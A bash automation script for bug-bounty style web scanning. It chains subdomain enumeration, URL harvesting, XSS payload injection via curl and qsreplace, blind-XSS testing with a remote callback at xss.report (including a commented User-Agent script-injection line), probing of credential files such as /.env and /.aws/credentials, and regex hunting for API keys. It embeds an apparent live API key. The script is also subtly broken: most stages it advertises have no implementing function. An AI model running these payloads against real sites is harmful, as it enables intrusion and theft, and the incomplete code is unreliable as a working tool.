#!/usr/bin/env bash

#Finding XSS with nuclei

#Tools used

#crt.sh (website)
#jq
#subfinder
#amass
#subzy
#anew
#aquatone & browser
#httpx  ( for sqli / payloads used : https://raw.githubusercontent.com/narasimha5x5/Payloads/main/sqli-sleep10.txt )
#nuclei ( Templates : $MY_TEMPLATES >> xss.yaml, htmli.yaml, lfi.yaml, ssti.yaml, AWS-S3-Bucket-Detect.yaml, oob.yaml, rce.yaml )
#notify
#qsreplace
#kxss >> go install github.com/Emoe/kxss@latest
#waybackurls
#gauplus
#hakrawler
#gospider
#crlfuzz
#Dalfox
#KNOXSS API ( https://knoxss.pro - set KNOXSS_KEY )
#urlencode   >> sudo apt install gridsite-clients
#Gf ( lfi & ssrf patterns )
#uro

#Payloads : https://raw.githubusercontent.com/narasimha5x5/Payloads/main/sqli-sleep10.txt >> ~/payloads/sqli-sleep10.txt

#>>Colors
RED="31"
YELLOW="33"
GREEN="32"
BLUE="34"
BOLDBLUE="\e[1;${BLUE}m"
BOLDRED="\e[1;${RED}m"
BOLDGREEN="\e[1;${GREEN}m"
BOLDYELLOW="\e[1;${YELLOW}m"
ENDCOLOR="\e[0m"

####################################
# ==> CONFIG (override via environment variables)

OUT="${OUTPUT_DIR:-$HOME/output-25}"                     # base output directory
TPL="${TEMPLATES_DIR:-$HOME/nuclei-templates}"           # nuclei-templates root
MY_TEMPLATES="${MY_TEMPLATES:-$TPL/my-templates}"        # custom templates
SQLI="${SQLI_PAYLOADS:-$HOME/payloads/sqli-sleep10.txt}" # time-based sqli payloads
XSS_CALLBACK="${XSS_CALLBACK:-https://xss.report/c/babutesting}" # dalfox blind-xss callback

# KNOXSS API (keep your key private; override with:  export KNOXSS_KEY=...)
KNOXSS_KEY="${KNOXSS_KEY:-42840054-6fba-40f1-b65d-6af9c53d3a01}"
KNOXSS_RATE="${KNOXSS_RATE:-4}"                          # seconds between KNOXSS calls (rate limit)

# Workflow controls (also settable via flags: -j / --only / --skip / --resume)
JOBS="${JOBS:-1}"   # concurrency: 1 = sequential (default), >1 = parallel
ONLY=""             # comma list of stages to run exclusively
SKIP=""             # comma list of stages to skip
RESUME=""           # non-empty = skip stages already completed

# Ordered stage list (this IS the sequential workflow order)
STAGES_ORDER=(subenum takeover screenshot urls js param-xss path-xss knoxss fuzz sqli \
              rce blind-rce htmli open-redirect cors exposures crlf ssti dalfox lfi ssrf \
              nuclei s3)
VALID_STAGES=" ${STAGES_ORDER[*]} "

####################################
# ==> HELPERS

# Pipe text into this to send a notification; no-op (drains stdin) if notify is absent.
_note() {
    if command -v notify >/dev/null 2>&1; then
        notify --silent 2>/dev/null
    else
        cat >/dev/null
    fi
}

# _notify_hit <file> <grep-pattern> <tag> : notify the first matching line in a results file.
_notify_hit() {
    [ -s "$1" ] || return 0
    local line
    line=$(grep -m1 -E "$2" "$1" 2>/dev/null)
    [ -n "$line" ] && printf '%s  [%s]\n' "$line" "$3" | _note
    return 0
}

# Read nuclei/httpx style output on stdin and print the first URL field per line.
_first_url() {
    awk '{ for (k=1;k<=NF;k++) if ($k ~ /^https?:\/\//) { print $k; break } }'
}

# _need_tpl <template-file> : returns 1 (and warns) if the template is missing.
_need_tpl() {
    if [ ! -f "$1" ]; then
        echo -e "${BOLDYELLOW}skip:${ENDCOLOR} template not found -> $1"
        return 1
    fi
    return 0
}

# _has_input <file> : returns 1 (and prints a skip notice) if the stage's input is empty.
_has_input() {
    if [ ! -s "$1" ]; then
        echo -e "${BOLDYELLOW}skip:${ENDCOLOR} no input yet -> $(basename "$1")"
        return 1
    fi
    return 0
}

# _count <file> : line count or 0.
_count() { if [ -f "$1" ]; then wc -l < "$1" | tr -d ' '; else echo 0; fi; }

# _have <tool> : true if an (optional) tool is installed.
_have() { command -v "$1" >/dev/null 2>&1; }

# _preflight : verify required CLI tools + data files before scanning (never installs).
_preflight() {
    local required=(curl jq subfinder amass subzy anew httpx aquatone waybackurls \
                    gauplus hakrawler qsreplace kxss nuclei dalfox crlfuzz ffuf gf)
    local optional=(notify gospider uro urlencode subjs getJS arjun katana dnsx)
    local miss=()

    local t
    for t in "${required[@]}"; do
        command -v "$t" >/dev/null 2>&1 || miss+=("$t")
    done

    if [ "${#miss[@]}" -gt 0 ]; then
        echo -e "${BOLDRED}Missing required tools:${ENDCOLOR} ${miss[*]}"
        echo -e "${BOLDYELLOW}Install the tools above, then re-run. Nothing was scanned.${ENDCOLOR}"
        exit 1
    fi

    for t in "${optional[@]}"; do
        command -v "$t" >/dev/null 2>&1 || echo -e "${BOLDYELLOW}(optional) not found:${ENDCOLOR} $t"
    done

    [ -e "$TPL" ]          || echo -e "${BOLDYELLOW}warning:${ENDCOLOR} nuclei-templates not found -> $TPL"
    [ -e "$MY_TEMPLATES" ] || echo -e "${BOLDYELLOW}warning:${ENDCOLOR} custom templates not found -> $MY_TEMPLATES (xss/lfi/ssti/... stages will be skipped)"
    [ -e "$SQLI" ]         || echo -e "${BOLDYELLOW}warning:${ENDCOLOR} sqli payloads not found -> $SQLI (SQLi stage will be skipped)"
}

####################################
# ==> STAGES

_banner() {

#>>-------output directory + per-domain directory----------<<

mkdir -p "$OUT/$i/vulns" "$OUT/$i/.done"

#>>----reset per-domain timer----<<
SECONDS=0

#>>----BANNER----<<

echo -e "

${BOLDGREEN}Alert${ENDCOLOR}"
echo -e "${BOLDRED}
██████╗ ███████╗
╚════██╗██╔════╝
 █████╔╝███████╗
██╔═══╝ ╚════██║
███████╗███████║
╚══════╝╚══════╝${ENDCOLOR}"

echo -e "☠ ${BOLDGREEN}Launching...🚀
${ENDCOLOR}"

#>>>>>>>>>>>>>|<<<<<<<<<<<<<<

printf "🕵️‍ Scan Started for %s " "$i" | _note

echo -e " ${BOLDGREEN}

🏇 Scan Started for${ENDCOLOR} $i

${BOLDRED}Relax yourself 🛀
${ENDCOLOR}"
}


_sub-enmu() {

#> SUBDOMAIN ENUMERATION

echo -e "🌐 ${BOLDYELLOW}Gathering sub-domains with${ENDCOLOR} ${BOLDRED}crt.sh${ENDCOLOR},${BOLDRED}subfinder${ENDCOLOR} & ${BOLDRED}amass${ENDCOLOR} ...🔍"

curl -s "https://crt.sh/?q=%25.$i&output=json" | jq -r '.[].name_value' 2>/dev/null | sed 's/\*\.//g' | sort -u | grep -o "\w.*$i" | anew "$OUT/$i/subdomains.txt" 2> /dev/null
echo "$i" | subfinder -silent | httpx --silent | sed -E 's/^\s*.*:\/\///g' | anew "$OUT/$i/subdomains.txt" 2> /dev/null
amass enum -passive -d "$i" | anew "$OUT/$i/subdomains.txt" 2> /dev/null
}

_urls() {
#>>URLs_gathering<<#

_has_input "$OUT/$i/subdomains.txt" || return 0

echo -e "⏳ ${BOLDYELLOW}URLs collecting from Waybackurls , Gau & hakrawler 🕸️ ${ENDCOLOR}"

cat "$OUT/$i/subdomains.txt" | httpx -silent | anew -q "$OUT/$i/urls.txt"
cat "$OUT/$i/subdomains.txt" | waybackurls | anew -q "$OUT/$i/urls.txt"
cat "$OUT/$i/subdomains.txt" | gauplus -subs -t 50 | anew -q "$OUT/$i/urls.txt"
echo "$i" | httpx -silent | hakrawler -d 10 -subs -t 1000 -u | grep "$i" | anew -q "$OUT/$i/urls.txt"
#cat "$OUT/$i/subdomains.txt" | httpx -silent | while read domain ;do gospider -s $domain -d 10 -c 20 -t 50 -K 3 --no-redirect --js -a -w --sitemap --subs ;done | rev | awk '{print $1}' | rev | sort -u >> "$OUT/$i/gospider-data.txt"
#cat "$OUT/$i/gospider-data.txt" | grep -Eo "(http|https)://[a-zA-Z0-9./?=_%:-]*" | grep "$i/" | anew -q "$OUT/$i/urls.txt"

[ -s "$OUT/$i/urls.txt" ] && cat "$OUT/$i/urls.txt" | grep "?" | grep "=" | qsreplace | grep "$i" | awk -F'?|=&|=' '{for(i=2;i<NF;i++) print $1 "?" $i "="}' | sort -u | anew -q "$OUT/$i/param-urls.txt"

#>>---Optional: discover hidden parameters with arjun (skips if not installed)---<<#
if _have arjun; then
    echo -e "${BOLDYELLOW}Discovering hidden params with arjun...${ENDCOLOR}🔎"
    cat "$OUT/$i/subdomains.txt" | httpx -silent -nc | head -30 | while IFS= read -r u; do
        arjun -u "$u" -q -oT /dev/stdout 2>/dev/null
    done | grep -aE '^https?://' | grep "$i" | anew -q "$OUT/$i/param-urls.txt"
fi


#>>---Testing URLs with KXSS---<<#
echo -e "${BOLDRED}KXSS on duty ${ENDCOLOR} 🤗"

[ -s "$OUT/$i/param-urls.txt" ] && cat "$OUT/$i/param-urls.txt" | kxss | awk '{print $2}' | sort -u | anew -q "$OUT/$i/vulns/kxss-output.txt"
}

_param-xss() {
#>>---------Param-based-XSS-------<<
#using this three payloads 👇
 #1) "><script>confirm(25)</script>
 #2) "><img src=x onerror=confirm(25)>
 #3) ">/><svg/onload=confirm(25)>

_has_input "$OUT/$i/vulns/kxss-output.txt" || return 0

echo -e "${BOLDRED}Checking for param based XSS ${ENDCOLOR}🎯"
#using curl
cat "$OUT/$i/vulns/kxss-output.txt" | awk -F? 'NF==1 { s[$1] } NF>1  { split($2,q,"&"); for (i in q) d[$1][q[i]] } END   { for (u in d) {c=""; for (i in d[u]) c=(c "&" i); print u "?" substr(c,2)}; for (u in s) print u }' | qsreplace '"><script>confirm(25)</script>' | while read host ;do curl --silent --path-as-is --insecure "$host" | grep -qs '<script>confirm(25)</script>' && echo "$host" >> "$OUT/$i/vulns/param-xss.txt" || echo -e "$host" ;done | qsreplace '"><img src=x onerror=confirm(25)>' | while read host ;do curl --silent --path-as-is --insecure "$host" | grep -qs '<img src=x onerror=confirm(25)>' && echo "$host" >> "$OUT/$i/vulns/param-xss.txt" || echo -e "$host" ;done | qsreplace "\">/><svg/onload=confirm(25)>" | while read host ;do curl --silent --path-as-is --insecure "$host" | grep -qs '<svg/onload=confirm(25)>' && echo "$host" >> "$OUT/$i/vulns/param-xss.txt" || echo -e "$host" ;done | qsreplace >> "$OUT/$i/vulns/xss-fails.txt"

# de-dup outputs so re-runs don't pile up
[ -f "$OUT/$i/vulns/param-xss.txt" ] && sort -u -o "$OUT/$i/vulns/param-xss.txt" "$OUT/$i/vulns/param-xss.txt"
[ -f "$OUT/$i/vulns/xss-fails.txt" ] && sort -u -o "$OUT/$i/vulns/xss-fails.txt" "$OUT/$i/vulns/xss-fails.txt"

_notify_hit "$OUT/$i/vulns/param-xss.txt" '^https?://' 'Vulnerable-XSS'
}

_path-xss() {
#>>---------Path-based-XSS--------<<

_has_input "$OUT/$i/urls.txt" || return 0
_need_tpl "$MY_TEMPLATES/xss.yaml" || return 0

echo -e "${BOLDRED}Checking for path based XSS ${ENDCOLOR}🎯"

cat "$OUT/$i/urls.txt" | cut -d '?' -f 1 | sort -u | sed 's:/\?$:/:g' | sort -u | grep "$i" | nuclei -t "$MY_TEMPLATES/xss.yaml" -silent | _first_url | anew -q "$OUT/$i/vulns/path-xss.txt"

_notify_hit "$OUT/$i/vulns/path-xss.txt" '^https?://' 'Vulnerable-path_XSS'
}

_htmli() {
_has_input "$OUT/$i/vulns/xss-fails.txt" || return 0
_need_tpl "$MY_TEMPLATES/htmli.yaml" || return 0

echo -e "${BOLDRED}Checking for HTMLi ${ENDCOLOR}💉"

cat "$OUT/$i/vulns/xss-fails.txt" | nuclei -t "$MY_TEMPLATES/htmli.yaml" -silent | _first_url | anew -q "$OUT/$i/vulns/htmli.txt"
_notify_hit "$OUT/$i/vulns/htmli.txt" '^https?://' 'Vulnerable-HTMLi'
}

_dalfox() {
#>>--------Dalfox rechecking failed xss urls----<<

_has_input "$OUT/$i/vulns/xss-fails.txt" || return 0

echo -e "${BOLDBLUE}Dalfox rechecking failed XSS urls${ENDCOLOR} 🦊"

cat "$OUT/$i/vulns/xss-fails.txt" | dalfox pipe -b "${XSS_CALLBACK}?dalfox" --no-color -S -H "X-Bugbounty: Testing" -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.77 Safari/537.36" | anew -q "$OUT/$i/vulns/dalfox-results.txt"

 [ -s "$OUT/$i/vulns/dalfox-results.txt" ] && head -1 "$OUT/$i/vulns/dalfox-results.txt" | xargs -I@ echo "Dal🦊 results : @   #Check more here  >> $i " | _note
}

#>>--------Blind XSS User-agent place-----------<<

#cat "$OUT/$i/param-urls.txt" | xargs -n 1 curl -H $'User-Agent:\'>\"></title></style></textarea></script><script src=https://xss.report/c/babutesting?useragent.via.25.sh></script>'



_js() {
#>>--------JS recon: endpoints + secrets--------<<
# Expands attack surface by pulling in-scope URLs out of JS back into the scan,
# and flags hard-coded secrets/keys. Optional helpers: subjs, getJS.

_has_input "$OUT/$i/urls.txt" || return 0

echo -e "${BOLDRED}Harvesting JavaScript (endpoints + secrets) ${ENDCOLOR}📜"

local d="$OUT/$i" jsurls="$OUT/$i/js-urls.txt"

grep -aiE '\.js([?#]|$)' "$d/urls.txt" | httpx -silent -mc 200 -nc | anew -q "$jsurls"
_have subjs && cat "$d/urls.txt"        | subjs 2>/dev/null | httpx -silent -mc 200 -nc | anew -q "$jsurls"
_have getJS && cat "$d/subdomains.txt"  | getJS --complete 2>/dev/null | httpx -silent -mc 200 -nc | anew -q "$jsurls"

if [ ! -s "$jsurls" ]; then echo -e "${BOLDYELLOW}skip:${ENDCOLOR} no JS files found"; return 0; fi

local bodies; bodies=$(mktemp)
while IFS= read -r j; do curl -s --max-time 15 --insecure "$j"; echo; done < "$jsurls" > "$bodies"

# in-scope absolute URLs found in JS -> feed back into the scan
grep -aoE 'https?://[A-Za-z0-9._~:/?#@!$&()*+,;=%-]+' "$bodies" | grep "$i" | anew -q "$d/urls.txt"
# refresh param-urls so downstream injection stages test the newly-found endpoints too
[ -s "$d/urls.txt" ] && cat "$d/urls.txt" | grep "?" | grep "=" | qsreplace | grep "$i" | awk -F'?|=&|=' '{for(i=2;i<NF;i++) print $1 "?" $i "="}' | sort -u | anew -q "$d/param-urls.txt"

# relative paths (noisy, for manual review)
grep -aoE '/[A-Za-z0-9._~/-]{3,}' "$bodies" | sort -u | anew -q "$d/js-endpoints.txt"

# high-signal secrets / keys
local pat='(AIza[0-9A-Za-z_-]{35}|sk_live_[0-9a-zA-Z]{20,}|ghp_[0-9A-Za-z]{36}|xox[baprs]-[0-9A-Za-z-]{10,}|(aws_access_key_id|aws_secret_access_key|api[_-]?key|apikey|access[_-]?token|auth[_-]?token|client[_-]?secret|private[_-]?key|x-api-key)[^A-Za-z0-9]{1,4}[A-Za-z0-9_.-]{6,})'
grep -aoiE "$pat" "$bodies" | sort -u | anew -q "$d/vulns/js-secrets.txt"

rm -f "$bodies"
_notify_hit "$d/vulns/js-secrets.txt" '.' 'Possible-Secret-in-JS'
}

_exposures() {
#>>--------Exposed files / panels--------<<

_has_input "$OUT/$i/subdomains.txt" || return 0

echo -e "${BOLDRED}Checking for exposed files & panels ${ENDCOLOR}🗝️"

local out="$OUT/$i/vulns/exposures.txt"
local paths="/.git/config,/.git/HEAD,/.env,/.env.local,/.svn/entries,/.DS_Store,/config.json,/config.php.bak,/.htpasswd,/docker-compose.yml,/.gitlab-ci.yml,/server-status,/actuator,/actuator/health,/actuator/env,/phpinfo.php,/info.php,/wp-config.php.bak,/.aws/credentials,/backup.zip,/backup.sql,/dump.sql"

cat "$OUT/$i/subdomains.txt" | httpx -silent -nc -path "$paths" -mc 200,401,403 -title -sc -cl -t 100 2>/dev/null | anew -q "$out"

_notify_hit "$out" 'http' 'Possible-Exposure'
}

_summary() {
#>>--------Findings summary--------<<
local v="$OUT/$i/vulns" s="$OUT/$i/summary.txt"
{
    echo "================ Summary : $i ================"
    printf '%-18s %s\n' "subdomains"  "$(_count "$OUT/$i/subdomains.txt")"
    printf '%-18s %s\n' "urls"        "$(_count "$OUT/$i/urls.txt")"
    printf '%-18s %s\n' "param-urls"  "$(_count "$OUT/$i/param-urls.txt")"
    echo "---------------- findings -------------------"
    printf '%-18s %s\n' "sub-takeover" "$(grep -c VULNERABLE "$v/sub-takeover.txt" 2>/dev/null || echo 0)"
    printf '%-18s %s\n' "param-xss"    "$(_count "$v/param-xss.txt")"
    printf '%-18s %s\n' "path-xss"     "$(_count "$v/path-xss.txt")"
    printf '%-18s %s\n' "knoxss"       "$(_count "$v/knoxss.txt")"
    printf '%-18s %s\n' "sqli"         "$(_count "$v/sqli.txt")"
    printf '%-18s %s\n' "rce"          "$(_count "$v/rce.txt")"
    printf '%-18s %s\n' "blind-rce"    "$(_count "$v/blind-rce.txt")"
    printf '%-18s %s\n' "htmli"        "$(_count "$v/htmli.txt")"
    printf '%-18s %s\n' "open-redirect" "$(_count "$v/Url-redirect.txt")"
    printf '%-18s %s\n' "crlf"         "$(_count "$v/crlf.txt")"
    printf '%-18s %s\n' "ssti"         "$(_count "$v/ssti.txt")"
    printf '%-18s %s\n' "lfi"          "$(_count "$v/lfi.txt")"
    printf '%-18s %s\n' "ssrf"         "$(_count "$v/ssrf.txt")"
    printf '%-18s %s\n' "dalfox"       "$(_count "$v/dalfox-results.txt")"
    printf '%-18s %s\n' "s3-buckets"   "$(_count "$v/s3-buckets.txt")"
    printf '%-18s %s\n' "cors"         "$(_count "$v/cors.txt")"
    printf '%-18s %s\n' "exposures"    "$(_count "$v/exposures.txt")"
    printf '%-18s %s\n' "nuclei-fuzz"  "$(_count "$v/nuclei-fuzz.txt")"
    printf '%-18s %s\n' "js-secrets"   "$(_count "$v/js-secrets.txt")"
    echo "---------------- nuclei ---------------------"
    printf '%-18s %s\n' "info"     "$(_count "$OUT/$i/nuclei-results/info.txt")"
    printf '%-18s %s\n' "low"      "$(_count "$OUT/$i/nuclei-results/low.txt")"
    printf '%-18s %s\n' "medium"   "$(_count "$OUT/$i/nuclei-results/medium.txt")"
    printf '%-18s %s\n' "high"     "$(_count "$OUT/$i/nuclei-results/high.txt")"
    printf '%-18s %s\n' "critical" "$(_count "$OUT/$i/nuclei-results/critical.txt")"
    echo "============================================="
} | tee "$s"
}

_end() {
echo -e "
  *  *  *

${BOLDGREEN} End${ENDCOLOR} ${BOLDRED}<3${ENDCOLOR} ✌️  >>  $i"
echo "
End <3 $i " | _note

duration=$SECONDS
echo "Scan completed in : $(($duration / 60)) minutes and $(($duration % 60)) seconds."
}

####################################
# ==> SCHEDULER

# _stage_fn <name> : print the function that implements a stage.
_stage_fn() {
    case "$1" in
        subenum) echo _sub-enmu ;;
        urls) echo _urls ;;
        js) echo _js ;;
        param-xss) echo _param-xss ;;
        path-xss) echo _path-xss ;;
        dalfox) echo _dalfox ;;
        *) return 1 ;;
    esac
}

# _stage_active <name> : 0 if the stage should run given --only / --skip.
_stage_active() {
    local snm="$1"
    if [ -n "$ONLY" ]; then case ",$ONLY," in *",$snm,"*) ;; *) return 1 ;; esac; fi
    if [ -n "$SKIP" ]; then case ",$SKIP," in *",$snm,"*) return 1 ;; esac; fi
    return 0
}

# _run_stage <name> : honour selection + resume, run it, then mark done.
_run_stage() {
    local snm="$1" fn marker
    _stage_active "$snm" || return 0
    fn=$(_stage_fn "$snm") || { echo -e "${BOLDYELLOW}warning:${ENDCOLOR} unknown stage '$snm'"; return 0; }
    marker="$OUT/$i/.done/$snm"
    if [ -n "$RESUME" ] && [ -f "$marker" ]; then
        echo -e "${BOLDYELLOW}resume:${ENDCOLOR} skipping $snm (already done)"
        return 0
    fi
    "$fn"
    mkdir -p "$OUT/$i/.done" && : > "$marker"
}

# _run_group <stage...> : run stages respecting the JOBS concurrency limit.
_run_group() {
    local snm
    if [ "$JOBS" -le 1 ]; then
        for snm in "$@"; do _run_stage "$snm"; done
    else
        for snm in "$@"; do
            while [ "$(jobs -rp | wc -l | tr -d ' ')" -ge "$JOBS" ]; do sleep 0.3; done
            _run_stage "$snm" &
        done
        wait
    fi
}

_main() {
_banner

if [ "$JOBS" -le 1 ]; then
    # ---- sequential (default) : original workflow order ----
    local snm
    for snm in "${STAGES_ORDER[@]}"; do _run_stage "$snm"; done
else
    # ---- parallel : dependency-aware phases, bounded by -j ----
    _run_group subenum
    ( _run_stage nuclei ) &            # longest independent stage runs in background
    npid=$!
    _run_group takeover screenshot crlf urls                                   # barrier: urls ready
    _run_group js cors exposures                                               # js enriches param-urls before injection stages
    _run_group param-xss path-xss knoxss fuzz sqli rce blind-rce open-redirect ssti lfi ssrf
    _run_group htmli dalfox            # need xss-fails from param-xss
    wait "$npid" 2>/dev/null           # nuclei results feed s3 + summary
    _run_stage s3                      # runs alone last (recursively greps the output dir)
fi

_summary
_end
}

##################################
# ==> CLI

domain=
domains=

_usage() {
    echo "Usage:
    ./25.sh -d example.com
    ./25.sh -dl targets.txt

Options:
    -d   <domain>     scan a single domain
    -dl  <file>       scan a list of domains (one per line)
    -j   <N>          concurrency (default 1 = sequential; >1 = parallel)
    --only  a,b,c     run ONLY these stages
    --skip  a,b,c     skip these stages
    --resume          skip stages already completed (per-domain .done markers)
    --stages          list all stage names and exit
    -h, --help        show this help

Stages:
    ${STAGES_ORDER[*]}

Environment overrides:
    OUTPUT_DIR     output base dir   (default: \$HOME/output-25)
    TEMPLATES_DIR  nuclei-templates  (default: \$HOME/nuclei-templates)
    MY_TEMPLATES   custom templates  (default: \$TEMPLATES_DIR/my-templates)
    SQLI_PAYLOADS  sqli payload list (default: \$HOME/payloads/sqli-sleep10.txt)
    XSS_CALLBACK   dalfox blind-xss  (default: https://xss.report/c/babutesting)
    KNOXSS_KEY     KNOXSS API key    (required for the knoxss stage)
    KNOXSS_RATE    seconds between KNOXSS calls (default: 4)
    JOBS           default concurrency if -j not given (default: 1)"
}

_check_names() {   # warn on unknown stage names in a comma list
    local n; local IFS=','
    for n in $1; do
        [ -z "$n" ] && continue
        case "$VALID_STAGES" in *" $n "*) ;; *) echo -e "${BOLDYELLOW}warning:${ENDCOLOR} unknown stage '$n' (see --stages)" ;; esac
    done
}

_targets() {
    [ -n "$domain" ] && printf '%s\n' "$domain"
    if [ -n "$domains" ]; then
        if [ -f "$domains" ]; then
            cat "$domains"
        else
            echo -e "${BOLDRED}error:${ENDCOLOR} target list not found -> $domains" >&2
        fi
    fi
}

_cli() {
    # ---- argument flags ----
    while [ -n "$1" ]; do
        case $1 in
            -d)        domain=$2; shift ;;
            -dl)       domains=$2; shift ;;
            -j)        JOBS=$2; shift ;;
            --only)    ONLY=$2; shift ;;
            --skip)    SKIP=$2; shift ;;
            --resume)  RESUME=1 ;;
            --stages)  echo "${STAGES_ORDER[*]}"; exit 0 ;;
            -h|--help) _usage; exit 0 ;;
            *)
                echo -e "${BOLDRED}Unknown option:${ENDCOLOR} $1"
                _usage
                exit 1 ;;
        esac
        shift
    done

    # ---- validate ----
    case $JOBS in ''|*[!0-9]*) echo -e "${BOLDRED}error:${ENDCOLOR} -j needs a number"; exit 1 ;; esac
    [ "$JOBS" -lt 1 ] && JOBS=1
    [ -n "$ONLY" ] && _check_names "$ONLY"
    [ -n "$SKIP" ] && _check_names "$SKIP"

    if [ -z "$domain" ] && [ -z "$domains" ]; then
        _usage
        exit 1
    fi

    # verify tooling once, before touching any target
    _preflight

    mkdir -p "$OUT/logs"

    while IFS= read -r i; do
        i=$(printf '%s' "$i" | tr -d '[:space:]')
        [ -z "$i" ] && continue
        logfile="$OUT/logs/$i-$(date +%Y%m%d-%H%M%S).log"
        _main 2>&1 | tee -a "$logfile"
    done < <(_targets | sort -u)
}

# Only run when executed directly (allows sourcing for tests/reuse).
if [ "${BASH_SOURCE[0]}" = "${0}" ]; then
    _cli "$@"
fi
